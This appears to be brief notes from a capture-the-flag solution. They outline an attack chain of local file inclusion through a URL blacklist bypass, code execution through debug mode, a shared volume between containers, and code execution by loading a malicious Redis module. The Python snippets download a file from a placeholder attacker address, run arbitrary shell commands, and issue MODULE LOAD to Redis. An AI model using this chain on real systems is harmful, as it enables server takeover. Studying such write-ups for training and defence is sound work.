1. LFI through bypass of url blacklist with https://anythinglah#.jpg
2. debug true rce
3. notice that both container has a shared volume
4. redis module load rce

https://github.com/n0b0dyCN/RedisModules-ExecuteCommand
make malicious .so module

upload via whatever means you want, i just do 
urllib.request.urlretrieve('attack_ip')

subprocess.run(['your_command'], shell=True, capture_output=True, text=True).stdout
r = redis.Redis(host='redis', port=6379, decode_responses=True)
r.execute_command('MODULE', 'LOAD', '/uploads/tes/module.so')    